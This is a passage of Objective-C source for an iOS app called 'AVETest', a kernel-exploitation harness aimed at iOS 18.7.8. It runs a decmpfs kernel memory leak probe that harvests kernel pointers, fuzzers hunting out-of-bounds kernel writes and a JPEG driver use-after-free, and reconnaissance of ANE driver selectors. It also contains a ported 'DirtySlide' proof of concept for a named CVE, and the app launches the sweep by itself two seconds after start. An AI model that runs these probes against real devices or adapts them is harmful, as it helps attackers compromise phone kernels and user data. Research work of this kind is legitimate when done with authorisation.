    printf("[i] %s: scanned %zu regions nonzero=%d uniq_kptrs=%d\n",
           tag, regions, nonzero, nseen);
    for (int i = 0; i < nseen && i < 24; i++)
        printf("[i] %s: kptr[%d] = 0x%llx\n", tag, i, (unsigned long long)seen[i]);
    fflush(stdout);
}

static void decmpfs_abyss(void)
{
    printf("[i] abyss: Stored type-10 decmpfs underflow leak probe\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"abyss.bin"];
    const char *cpath = path.UTF8String;

    // CHUNKS 1-byte-ish stored chunks; each 64kB chunk leaks pages 1-3
    // NOTE: 32 chunks (2MB mmap) black-screened the app - reverted to 8
    const int CHUNKS = 8;
    const size_t CHUNK = 65536, SIZE = (size_t)CHUNKS * CHUNK;
    uint32_t table = (CHUNKS + 1) * 4;
    uint8_t rsrc[4096]; memset(rsrc, 0, sizeof(rsrc));
    memcpy(rsrc, &table, 4);
    size_t roff = table;
    for (int i = 0; i < CHUNKS; i++) {
        uint32_t end = (uint32_t)(roff + 2);
        memcpy(rsrc + 4 + 4 * i, &end, 4);
        rsrc[roff++] = 0xCC; rsrc[roff++] = 'A';
    }
    size_t rlen = roff;

    int mk = decmpfs_mkfile(cpath, 10, SIZE, rsrc, rlen, NULL, 0);
    printf("[i] abyss: mkfile kr=%d\n", mk);
    if (mk != 0) { unlink(cpath); return; }

    int mfd = open(cpath, O_RDONLY);
    if (mfd < 0) { printf("[i] abyss: reopen errno=%d\n", errno); unlink(cpath); return; }
    uint8_t *m = mmap(NULL, SIZE, PROT_READ, MAP_PRIVATE, mfd, 0);
    if (m == MAP_FAILED) {
        printf("[i] abyss: mmap errno=%d\n", errno);
        close(mfd); unlink(cpath); return;
    }
    madvise(m, SIZE, MADV_RANDOM);
    // touch page 1 of each chunk (offset+16384) to trigger the decode+leak
    volatile uint8_t t = 0;
    for (int c = 0; c < CHUNKS; c++)
        for (size_t p = CHUNK / 4; p < CHUNK; p += CHUNK / 4)
            t ^= m[c * CHUNK + p];
    printf("[i] abyss: touched, t=%#x scanning...\n", t);
    decmpfs_scan_leak("abyss", m, SIZE, CHUNK, CHUNK/4, CHUNK);
    munmap(m, SIZE);
    close(mfd);
    unlink(cpath);
    printf("[i] abyss: probe done\n");
}

// ===== decmpfs ResourceFork table write-fuzz =====
// end_offset[] is fully user-controlled (u32 cumulative). If the decoder
// trusts it for write positioning without validation -> OOB kernel write.
// Fuzz table_size / offsets / chunk counts / decmpfs type+usize combos.
// Panic anywhere = primitive found; clean finish = surface is read-only.
// rsrcfz v2: open() validates decmpfs -> garbage tables die with EINVAL
// before reaching the decoder. New strategy: build VALID tables, then
// create *consistency mismatches* that pass open but confuse pagein:
//  - usize implies more 64kB chunks than the table has entries
//    => decoder reads end_offset[] past the table into chunk data
//  - table_size field lies about entry count / data start
//  - duplicate end_offsets (zero-size chunks), truncated last offset
// Histogram of mk/open/mmap/touch outcomes printed at end.
static int g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail, g_rsz_touched;

// build resource fork: table_size=(K+1)*4, K ascending end_offsets,
// then `dlen` bytes of chunk payload. Returns blob length.
static size_t rsrc_build(uint8_t *b, size_t cap, uint32_t table_size,
                         const uint32_t *offs, int k, size_t dlen)
{
    memset(b, 0, cap);
    memcpy(b, &table_size, 4);
    for (int i = 0; i < k; i++) memcpy(b + 4 + 4 * i, &offs[i], 4);
    size_t data_at = table_size < cap ? table_size : cap;
    memset(b + data_at, 0x41, dlen < cap - data_at ? dlen : cap - data_at);
    return data_at + dlen < cap ? data_at + dlen : cap;
}

static void decmpfs_rsrc_fuzz(void)
{
    printf("[i] rsrcfz: ResourceFork consistency fuzz v2 start\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"rsfz.bin"];
    const char *cpath = path.UTF8String;

    uint8_t rsrc[3800];
    int attempts = 0;
    g_rsz_mkfail = g_rsz_openfail = g_rsz_mmapfail = g_rsz_touched = 0;

    // baseline: K chunks each 2 bytes stored, usize = K*64kB
    // mutation classes applied per (type,K,usize_chunks) combo
    static const int TYPES[] = {10, 12, 14};
    // usize in chunks: table will have fewer/more entries than this
    static const int UCH[] = {4, 8, 16, 64, 256};
    static const int TBL[] = {1, 4, 8, 16};

    for (unsigned t = 0; t < sizeof(TYPES)/sizeof(TYPES[0]); t++) {
        for (unsigned uc = 0; uc < sizeof(UCH)/sizeof(UCH[0]); uc++) {
            for (unsigned tb = 0; tb < sizeof(TBL)/sizeof(TBL[0]); tb++) {
                for (int mut = 0; mut < 6; mut++) {
                    attempts++;
                    int K = TBL[tb];
                    uint32_t table = (K + 1) * 4;
                    uint32_t offs[20];
                    // valid ascending offsets, 2 bytes per chunk
                    uint32_t cur = table;
                    for (int i = 0; i < K; i++) { cur += 2; offs[i] = cur; }
                    // mutation classes
                    switch (mut) {
                    case 1: // table_size lies: claims fewer entries
                        table = (K > 2 ? K - 2 : 1) * 4; break;
                    case 2: // duplicate offsets -> zero-size chunks
                        if (K > 2) { offs[K/2] = offs[K/2 - 1]; } break;
                    case 3: // last offset truncated (chunk larger than data)
                        if (K > 0) offs[K-1] = table + 1; break;
                    case 4: // non-monotonic dip in the middle
                        if (K > 4) offs[K/2] = table; break;
                    case 5: // offset jumps far past blob
                        if (K > 0) offs[K-1] = 0xfffff000; break;
                    }
                    size_t rlen = rsrc_build(rsrc, sizeof(rsrc), table,
                                             offs, K, K * 2 + 64);
                    uint64_t usize = (uint64_t)UCH[uc] * 65536;
                    int mk = decmpfs_mkfile(cpath, TYPES[t], usize,
                                            rsrc, rlen, NULL, 0);
                    if (mk != 0) { g_rsz_mkfail++; continue; }
                    int mfd = open(cpath, O_RDONLY);
                    if (mfd < 0) { g_rsz_openfail++; unlink(cpath); continue; }
                    size_t msz = usize > (4u<<20) ? (4u<<20) : (size_t)usize;
                    if (msz < 4096) msz = 4096;
                    uint8_t *m = mmap(NULL, msz, PROT_READ, MAP_PRIVATE, mfd, 0);
                    if (m == MAP_FAILED) { g_rsz_mmapfail++; }
                    else {
                        // touch every 64kB chunk's second page -> force decode
                        volatile uint8_t acc = 0;
                        for (size_t off = 16384; off < msz; off += 65536)
                            acc ^= m[off];
                        (void)acc;
                        g_rsz_touched++;
                        munmap(m, msz);
                    }
                    close(mfd);
                    unlink(cpath);
                    if ((attempts & 0x1f) == 0) {
                        printf("[i] rsrcfz att=%d t=%d uc=%d tb=%d mut=%d "
                               "mk=%d op=%d mm=%d ok=%d\n",
                               attempts, TYPES[t], UCH[uc], TBL[tb], mut,
                               g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail,
                               g_rsz_touched);
                        fflush(stdout);
                    }
                }
            }
        }
    }
    printf("[i] rsrcfz: done attempts=%d mkfail=%d openfail=%d mmapfail=%d touched=%d\n",
           attempts, g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail, g_rsz_touched);
}

// ===== ANE H11ANEIn DirectPath recon =====
// census proved type1 opens from sandbox. CVE-2026-28928 (UAF),
// 43748/84494/112696 (OOB writes) live in this kext, fixed only in 27.2
// => alive on XS forever. No public PoC -> map the selector surface first.
static void ane_recon(void)
{
    printf("[i] ane: H11ANEIn selector recon start\n");
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching("H11ANEIn"), &it) != KERN_SUCCESS) {
        printf("[i] ane: no H11ANEIn service\n"); return;
    }
    io_service_t svc = IOIteratorNext(it);
    IOObjectRelease(it);
    if (!svc) { printf("[i] ane: no instance\n"); return; }

    for (uint32_t type = 0; type <= 3; type++) {
        io_connect_t c = 0;
        kern_return_t okr = IOServiceOpen(svc, mach_task_self(), type, &c);
        printf("[i] ane: open type=%u kr=%#x conn=%#x\n", type, okr, c);
        if (okr != KERN_SUCCESS || !c) continue;

        // struct-method selmap: 256B zeroed in, 256B out
        uint8_t in[256]; memset(in, 0, sizeof(in));
        uint8_t out[256]; size_t osz;
        for (uint32_t sel = 0; sel <= 63; sel++) {
            memset(out, 0, sizeof(out)); osz = sizeof(out);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, in, sizeof(in), out, &osz);
            if (kr != 0xe00002c7 /*kIOReturnUnsupported*/)
                printf("[i] ane: type%u sel%-3u struct kr=%#x osz=%lu\n",
                       type, sel, kr, (unsigned long)osz);
            fflush(stdout);
        }
        // scalar-method selmap: 4 scalar inputs
        uint64_t sv[4] = {0,1,2,3}; uint64_t so[16]; uint32_t sc;
        for (uint32_t sel = 0; sel <= 63; sel++) {
            memset(so, 0, sizeof(so)); sc = 16;
            kern_return_t kr = IOConnectCallScalarMethod(c, sel, sv, 4, so, &sc);
            if (kr != 0xe00002c7)
                printf("[i] ane: type%u sel%-3u scalar kr=%#x sc=%u so0=%#llx\n",
                       type, sel, kr, sc, (unsigned long long)so[0]);
            fflush(stdout);
        }
        IOServiceClose(c);
    }
    IOObjectRelease(svc);
    printf("[i] ane: recon done\n");
}

static void jpeg_fuzz43816(void)
{
    printf("[i] 43816: AppleJPEGDriver UAF fuzz start\n");
    io_service_t svc = jpeg_find_service();
    if (!svc) { printf("[i] 43816: service not found\n"); return; }
    io_connect_t c = 0;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 0, &c);
    printf("[i] 43816: open kr=%#x conn=%#x\n", okr, c);
    if (okr != KERN_SUCCESS || !c) { IOObjectRelease(svc); return; }

    // small fast surfaces for fuzzing
    uint32_t FW = 256, FH = 256;
    NSData *fjpeg = jpeg_make_data(FW, FH);
    IOSurfaceRef fsrc = jpeg_src_surface(fjpeg);
    IOSurfaceRef fdst = jpeg_dst_surface(FW, FH);
    uint32_t sID = fsrc ? IOSurfaceGetID(fsrc) : 0;
    uint32_t dID = fdst ? IOSurfaceGetID(fdst) : 0;
    printf("[i] 43816: src=%u dst=%u\n", sID, dID);
    if (!fsrc || !fdst) { IOServiceClose(c); IOObjectRelease(svc); return; }

    AJPEGStruct base;
    jpeg_fill(&base, sID, dID, FW, FH, 0, 0, 0);

    // Phase A: selector map — which selectors accept the 0x58 struct?
    for (uint32_t sel = 0; sel <= 15; sel++) {
        AJPEGStruct in = base; in.asyncToken = 0xA0 + sel;
        AJPEGStruct out = {0}; size_t osz = sizeof(out);
        kern_return_t kr = jfz_call(c, sel, &in, sizeof(in), &out, &osz);
        printf("[i] 43816: selmap sel=%u kr=%#x osz=%lu\n",
               sel, kr, (unsigned long)osz);
        fflush(stdout);
    }
    // struct size variants on sel1
    {
        static const size_t szs[] = {0x40, 0x50, 0x58, 0x60, 0x80, 0x100};
        for (int i = 0; i < 6; i++) {
            AJPEGStruct in = base;
            char tag[32]; snprintf(tag, sizeof(tag), "size-%#zx", szs[i]);
            AJPEGStruct out = {0}; size_t osz = sizeof(out);
            printf("[i] 43816: %s in=%#zx\n", tag, szs[i]); fflush(stdout);
            kern_return_t kr = jfz_call(c, 1, &in, szs[i], &out, &osz);
            printf("[i] 43816: %s kr=%#x\n", tag, kr); fflush(stdout);
        }
    }

    // baseline sync decode sanity
    jfz_case(c, 1, &base, "baseline-sync");

    // Phase B: single-field extremes (async token set -> non-blocking submit,
    // still exercises parse/queue paths; panic anywhere = hit)
    static const uint32_t EV[] = {0, 1, 2, 0x10, 0x100, 0x1000,
                                  0x7fffffff, 0x80000000, 0xfffffffe, 0xffffffff};
    // offsets verified vs packed AJPEGStruct (0x58 bytes)
    struct { const char *name; size_t off; } fields[] = {
        {"field_04",  4}, {"field_0C", 12}, {"field_10", 16},
        {"field_1C", 28}, {"width",    20}, {"height",   24},
        {"xOffset",  36}, {"yOffset",  40}, {"subsampling",44},
        {"flags",    32}, {"codecID",  72}, {"outWidth",76},
        {"outHeight",80}, {"field_54", 84},
    };
    char tag[64];
    for (unsigned f = 0; f < sizeof(fields)/sizeof(fields[0]); f++) {
        for (unsigned v = 0; v < sizeof(EV)/sizeof(EV[0]); v++) {
            AJPEGStruct in = base;
            // mostly SYNC now: async submits flooded codec queue (~1500 jobs)
            // -> system lag + wedged camera. 1-in-4 stays async for coverage.
            in.asyncToken = (v & 3) ? 0 : (0xB000 + f * 0x100 + v);
            *(uint32_t *)((char *)&in + fields[f].off) = EV[v];
            snprintf(tag, sizeof(tag), "fld-%s=%#x", fields[f].name, EV[v]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // asyncToken / asyncToken2 / field_40 64-bit extremes
    static const uint64_t EV64[] = {0, 1, 0xffffffffffffffffULL,
                                    0x8000000000000000ULL, 0x4141414141414141ULL};
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken = EV64[v];
        snprintf(tag, sizeof(tag), "tok=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.asyncToken2 = EV64[v];
        snprintf(tag, sizeof(tag), "tok2=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    for (unsigned v = 0; v < sizeof(EV64)/sizeof(EV64[0]); v++) {
        AJPEGStruct in = base;
        in.field_40 = EV64[v];
        snprintf(tag, sizeof(tag), "f40=%#llx", (unsigned long long)EV64[v]);
        jfz_case(c, 1, &in, tag);
    }
    // invalid surface IDs
    for (unsigned v = 0; v < 4; v++) {
        uint32_t bad[] = {0, 1, 0xffffffff, sID + 0x10000};
        AJPEGStruct in = base;
        in.sourceID = bad[v]; in.asyncToken = 0xC000 + v;
        snprintf(tag, sizeof(tag), "badsrc=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
        in = base; in.destID = bad[v]; in.asyncToken = 0xD000 + v;
        snprintf(tag, sizeof(tag), "baddst=%#x", bad[v]);
        jfz_case(c, 1, &in, tag);
    }

    // Phase C: sync decode with plausible-but-wrong combos (decode actually runs)
    // dst formats
    static const uint32_t FMTS[] = {0x42475241, 0x41524742, 0x7230316c,
                                    0x34323076, 0x3031386c, 0x58524742};
    for (unsigned i = 0; i < sizeof(FMTS)/sizeof(FMTS[0]); i++) {
        IOSurfaceRef ds = jfz_dst_fmt(FW, FH, FMTS[i], 4);
        if (!ds) { printf("[i] 43816: fmt %#x create failed\n", FMTS[i]); continue; }
        AJPEGStruct in;
        jpeg_fill(&in, sID, IOSurfaceGetID(ds), FW, FH, 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-fmt-%#x", FMTS[i]);
        jfz_case(c, 1, &in, tag);
        CFRelease(ds);
    }
    // declared dims vs real surface mismatches (sync, capped to stay fast)
    static const uint32_t DIMV[] = {32, 64, 128, 512, 1024, 2048, 4096, 0};
    for (unsigned i = 0; i < sizeof(DIMV)/sizeof(DIMV[0]); i++) {
        AJPEGStruct in;
        jpeg_fill(&in, sID, dID, DIMV[i], DIMV[i], 0, 0, 0);
        snprintf(tag, sizeof(tag), "sync-dim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
        // declared small, out large
        jpeg_fill(&in, sID, dID, FW, FH, 0, 0, 0);
        in.outWidth = DIMV[i]; in.outHeight = DIMV[i];
        snprintf(tag, sizeof(tag), "sync-outdim-%u", DIMV[i]);
        jfz_case(c, 1, &in, tag);
    }
    // buffer-size fields plausible mismatches (sync)
    {
        uint32_t bs[] = {0, 1, 0x100, FW*FH, FW*FH*4, FW*FH*2,
                         0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(bs)/sizeof(bs[0]); i++) {
            AJPEGStruct in = base;
            in.field_04 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f04-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_0C = bs[i];
            snprintf(tag, sizeof(tag), "sync-f0c-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
            in = base; in.field_10 = bs[i];
            snprintf(tag, sizeof(tag), "sync-f10-%#x", bs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }
    // codecID sweep sync
    for (uint32_t cd = 0; cd <= 8; cd++) {
        AJPEGStruct in = base; in.codecID = cd;
        snprintf(tag, sizeof(tag), "sync-cd-%u", cd);
        jfz_case(c, 1, &in, tag);
    }
    // subsampling / offsets / flags sync combos
    for (uint32_t sub = 0; sub <= 8; sub++) {
        AJPEGStruct in = base; in.subsampling = sub;
        snprintf(tag, sizeof(tag), "sync-sub-%u", sub);
        jfz_case(c, 1, &in, tag);
    }
    for (uint32_t fl = 0; fl <= 0xff; fl += 0x55) {
        AJPEGStruct in = base; in.flags = fl;
        snprintf(tag, sizeof(tag), "sync-fl-%#x", fl);
        jfz_case(c, 1, &in, tag);
    }
    {
        uint32_t offs[] = {1, 16, FW/2, FW-1, FW, FW+1, 0x7fffffff, 0xffffffff};
        for (unsigned i = 0; i < sizeof(offs)/sizeof(offs[0]); i++) {
            AJPEGStruct in = base;
            in.xOffset = offs[i]; in.yOffset = offs[i];
            snprintf(tag, sizeof(tag), "sync-off-%#x", offs[i]);
            jfz_case(c, 1, &in, tag);
        }
    }

    // Phase D: malformed JPEG payloads — mutate src surface bytes
    {
        size_t jlen = fjpeg.length;
        NSMutableData *mut = [fjpeg mutableCopy];
        uint8_t *jb = (uint8_t *)mut.mutableBytes;
        unsigned hits = 0;
        for (unsigned it = 0; it < 300 && !g_jpeg_stop; it++) {
            // random mutations
            unsigned nmut = 1 + (arc4random() % 8);
            for (unsigned m = 0; m < nmut; m++)
                jb[arc4random() % jlen] = arc4random() & 0xff;
            if (it % 3 == 0) jb[arc4random() % jlen] ^= 0xff;
            // occasionally truncate semantics: scribble tail
            if (it % 7 == 0 && jlen > 64)
                memset(jb + jlen - 64, arc4random() & 0xff, 64);
            IOSurfaceLock(fsrc, 0, NULL);
            memcpy(IOSurfaceGetBaseAddress(fsrc), jb, jlen);
            IOSurfaceUnlock(fsrc, 0, NULL);
            AJPEGStruct in = base;
            in.asyncToken = (it % 4 == 0) ? (0xE000 + it) : 0; // 1-in-4 async
            snprintf(tag, sizeof(tag), "jpegmut-%u", it);
            jfz_case(c, 1, &in, tag);
            hits++;
            if (it % 50 == 49) { // restore pristine jpeg
                IOSurfaceLock(fsrc, 0, NULL);
                memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
                IOSurfaceUnlock(fsrc, 0, NULL);
            }
        }
        // restore
        IOSurfaceLock(fsrc, 0, NULL);
        memcpy(IOSurfaceGetBaseAddress(fsrc), fjpeg.bytes, jlen);
        IOSurfaceUnlock(fsrc, 0, NULL);
        printf("[i] 43816: jpegmut done %u iters\n", hits);
    }

    // Phase E: churn — parallel conns, random params, tight open/close
    printf("[i] 43816: churn start\n");
    g_jpeg_stop = 0;
    dispatch_group_t cg = dispatch_group_create();
    for (int t = 0; t < 3; t++) {
        dispatch_group_async(cg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            char ctag[64];
            for (int it = 0; it < 150 && !g_jpeg_stop; it++) {
                io_connect_t tc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &tc) != KERN_SUCCESS || !tc)
                    break;
                AJPEGStruct in = base;
                in.asyncToken = (it % 8 == 0) ? (0xF000 + it) : 0; // rare async
                in.codecID = arc4random() % 6;
                in.subsampling = arc4random() % 6;
                in.flags = arc4random() & 0xff;
                in.field_04 = arc4random();
                in.field_0C = arc4random();
                in.field_10 = arc4random();
                in.xOffset = arc4random() % (FW * 2);
                in.yOffset = arc4random() % (FH * 2);
                in.outWidth = arc4random() % (FW * 4);
                in.outHeight = arc4random() % (FH * 4);
                snprintf(ctag, sizeof(ctag), "churn-t%d-i%d", t, it);
                jfz_case(tc, 1, &in, ctag);
                if ((it & 3) == 0) IOServiceClose(tc);
                else { /* keep some open briefly */ usleep(2000); IOServiceClose(tc); }
            }
        });
    }
    dispatch_group_wait(cg, dispatch_time(DISPATCH_TIME_NOW, 120 * NSEC_PER_SEC));
    g_jpeg_stop = 1;

    IOServiceClose(c);
    CFRelease(fsrc); CFRelease(fdst);
    IOObjectRelease(svc);
    printf("[i] 43816: fuzz done\n");
}

// ===== CVE-2026-43724 DirtySlide: vm_shared_region_slide_page_v5 OOB =====
// Missing in-page bounds check in the v5 slide walk, reachable via
// __shared_region_map_and_slide_2_np (syscall 536). Fixed in 18.7.10,
// vulnerable on 18.7.8. Ported from khanhduytran0/DirtySlide minimal PoC.
#define VM_PROT_ZF_LOCAL   0x10
#define VM_PROT_SLIDE_LOC  0x20
#define DS_PAGES           1024
#define DS_TARGET_SIZE     ((uint64_t)DS_PAGES * 0x4000)

typedef struct {
    int sf_fd;
    uint32_t sf_mappings_count;
    uint32_t sf_slide;
} ds_shared_file_np;

typedef struct {
    mach_vm_address_t sms_address;
    mach_vm_size_t    sms_size;
    mach_vm_offset_t  sms_file_offset;
    user_addr_t       sms_slide_size;
    user_addr_t       sms_slide_start;
    vm_prot_t         sms_max_prot;
    vm_prot_t         sms_init_prot;
} ds_mapping_slide_np;

typedef struct {
    uint32_t version;
    uint32_t page_size;
    uint32_t page_starts_count;
    uint32_t _unused_pad;
    uint64_t value_add;
    uint16_t page_starts[1024];
} ds_slide_info5;

extern int __shared_region_map_and_slide_2_np(uint32_t, const ds_shared_file_np *,
                                              uint32_t, const ds_mapping_slide_np *);
extern int __shared_region_check_np(uint64_t *);

static ds_slide_info5 g_fake_slide_info __attribute__((used, aligned(0x4000)));

static void ds_probe(void)
{
    printf("[i] 43724: DirtySlide probe start\n");
    static const char *dsc_paths[] = {
        "/System/Cryptexes/OS/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64e",
        "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64e",
        "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64",
        "/System/Cryptexes/OS/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64",
    };
    int dscFd = -1;
    for (int i = 0; i < 4; i++) {
        dscFd = open(dsc_paths[i], O_RDONLY, 0);
        if (dscFd >= 0) { printf("[i] 43724: dsc fd=%d path=%s\n", dscFd, dsc_paths[i]); break; }
    }
    if (dscFd < 0) { printf("[i] 43724: no dsc path opened errno=%d\n", errno); return; }

    memset(&g_fake_slide_info, 0, sizeof(g_fake_slide_info));
    g_fake_slide_info.version = 5;
    g_fake_slide_info.page_size = 0x4000;
    g_fake_slide_info.page_starts_count = 512 + 2;
    g_fake_slide_info.value_add = 0x4141414141414141ULL;
    for (int i = 0; i < 512; i++) g_fake_slide_info.page_starts[i] = 0x8000;

    uint32_t numFiles = 2, mapsCount = 2;
    ds_shared_file_np files[3];
    ds_mapping_slide_np maps[3];
    files[0] = (ds_shared_file_np){ -1, 1, 0 };
    files[1] = (ds_shared_file_np){ dscFd, mapsCount, 0 };
    maps[0] = (ds_mapping_slide_np){
        .sms_address = 0x182000000,
        .sms_size = 0x4000,
        .sms_file_offset = (mach_vm_offset_t)&g_fake_slide_info,
        .sms_slide_size = 0,
        .sms_slide_start = 0,
        .sms_max_prot = VM_PROT_READ | VM_PROT_WRITE,
        .sms_init_prot = VM_PROT_READ | VM_PROT_WRITE,
    };
    for (uint64_t i = 0; i < mapsCount; i++) {
        maps[i+1] = (ds_mapping_slide_np){
            .sms_address = 0x180000000 + i * DS_TARGET_SIZE,
            .sms_size = DS_TARGET_SIZE,
            .sms_file_offset = 0,
            .sms_slide_size = sizeof(ds_slide_info5),
            .sms_slide_start = 0x182000000,
            .sms_max_prot = VM_PROT_READ | VM_PROT_WRITE | VM_PROT_SLIDE_LOC,
            .sms_init_prot = VM_PROT_READ | VM_PROT_WRITE | VM_PROT_ZF_LOCAL,
        };
    }

    errno = 0;
    int result = __shared_region_map_and_slide_2_np(numFiles, files, mapsCount + 1, maps);
    printf("[i] 43724: map_and_slide result=%d errno=%d\n", result, errno);

    uint64_t dscBase = 0;
    int ckr = __shared_region_check_np(&dscBase);
    printf("[i] 43724: shared_region_check kr=%d base=0x%llx\n", ckr, dscBase);

    // bounded fault-scan like the reference PoC (may panic - that's the signal)
    if (dscBase) {
        int nz = 0;
        for (uint64_t i = dscBase; i < dscBase + 0x400000 && nz < 32; i += 0x4000) {
            uint64_t v = *(volatile uint64_t *)i;
            if (v) { printf("[i] 43724: dsc[%llx] = 0x%llx\n", i - dscBase, v); nz++; }
        }
        printf("[i] 43724: scan done nz=%d - kernel alive\n", nz);
    }
}

// ===== App shell =====
@interface RootVC : UIViewController
- (void)copyLog;
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f;
@end

@implementation RootVC
- (UIButton *)roundedButton:(NSString *)t color:(UIColor *)c frame:(CGRect)f
{
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:t forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont boldSystemFontOfSize:15];
    [b setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    b.backgroundColor = c;
    b.layer.cornerRadius = 12;
    b.clipsToBounds = YES;
    b.frame = f;
    return b;
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    // Dopamine-style dark background
    self.view.backgroundColor = [UIColor colorWithRed:0.10 green:0.10 blue:0.11 alpha:1];

    UILabel *title = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 54, self.view.bounds.size.width, 40)];
    title.text = @"AVETest";
    title.font = [UIFont boldSystemFontOfSize:32];
    title.textColor = UIColor.whiteColor;
    title.textAlignment = NSTextAlignmentCenter;
    title.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:title];

    CGFloat bw = (self.view.bounds.size.width - 56) / 2;
    UIButton *run = [self roundedButton:@"RUN SWEEP"
                                  color:[UIColor colorWithRed:0.04 green:0.52 blue:1.0 alpha:1]
                                  frame:CGRectMake(20, 106, bw, 48)];
    [run addTarget:self action:@selector(runIPv6) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:run];

    UIButton *copy = [self roundedButton:@"COPY LOG"
                                   color:[UIColor colorWithRed:0.17 green:0.17 blue:0.18 alpha:1]
                                   frame:CGRectMake(36 + bw, 106, bw, 48)];
    [copy addTarget:self action:@selector(copyLog) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:copy];

    UILabel *st = [[UILabel alloc] initWithFrame:
        CGRectMake(0, 162, self.view.bounds.size.width, 20)];
    st.text = @"iOS 18.7.8 · A12 · kernel probe";
    st.font = [UIFont systemFontOfSize:12];
    st.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    st.textAlignment = NSTextAlignmentCenter;
    st.autoresizingMask = UIViewAutoresizingFlexibleWidth;
    [self.view addSubview:st];

    // log card
    CGFloat cardY = 190;
    UIView *card = [[UIView alloc] initWithFrame:
        CGRectMake(12, cardY, self.view.bounds.size.width - 24,
                   self.view.bounds.size.height - cardY - 12)];
    card.backgroundColor = [UIColor colorWithRed:0.15 green:0.15 blue:0.16 alpha:1];
    card.layer.cornerRadius = 14;
    card.clipsToBounds = YES;
    card.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:card];

    gLogView = [[UITextView alloc] initWithFrame:CGRectInset(card.bounds, 8, 8)];
    gLogView.editable = NO;
    gLogView.backgroundColor = UIColor.clearColor;
    gLogView.textColor = [UIColor colorWithRed:0.92 green:0.92 blue:0.95 alpha:1];
    gLogView.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    gLogView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [card addSubview:gLogView];
}

- (void)copyLog
{
    NSString *txt = gLogBuf.length ? gLogBuf : (gLogView.text ?: @"");
    [UIPasteboard generalPasteboard].string = txt;
    printf("[i] UI: log copied to pasteboard (%lu chars)\n",
           (unsigned long)txt.length);
}

- (void)runRecon
{
    oursword_install_crash_handlers();
    printf("[i] AVETest: recon starting\n");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        dtrace_recon();
        ave_recon();
        printf("[i] AVETest: recon finished\n");
    });
}

- (void)runIPv6
{
    oursword_install_crash_handlers();
    [UIApplication sharedApplication].idleTimerDisabled = YES;
    printf("[i] AVETest: slim sweep starting\n");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        oursword_open_log();
        // sweep: live leads first. jpeg_uaf removed - CVE-2026-20687 fixed in 18.7.7.
        // ds_probe removed from auto-run - map_and_slide EINVAL dead end.
        svc_open_census();        // map reachable kernel attack surface first
        decmpfs_leak();           // 113910 LZBITMAP kernel mem disclosure (KASLR!)
        decmpfs_abyss();          // decmpfs bytes_read underflow -> uninit kernel pages
        decmpfs_rsrc_fuzz();      // ResourceFork end_offset table -> OOB write hunt
        ave_raw_probes();          // 64747 raw userclient (cheap, expect e00002e2)
        ave_recon();               // 64747 VT HEVC 10-bit multipass dims fuzz
        ane_recon();               // ANE DirectPath selmap - 28928/43748/84494/112696 live
        jpeg_fuzz43816();          // 43816 JPEG UAF - LAST: sync cases can hang driver
        // trimmed: ipv6_recon (28972 needs root), cmsg/groom/mcast already clean
        printf("[i] AVETest: slim sweep finished\n");
    });
}
@end

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property(nonatomic, strong) UIWindow *window;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)launchOptions
{
    oursword_open_log();
    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    self.window.rootViewController = [RootVC new];
    [self.window makeKeyAndVisible];
    printf("[i] AVETest: shell up, auto-starting slim sweep in 2s\n");
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
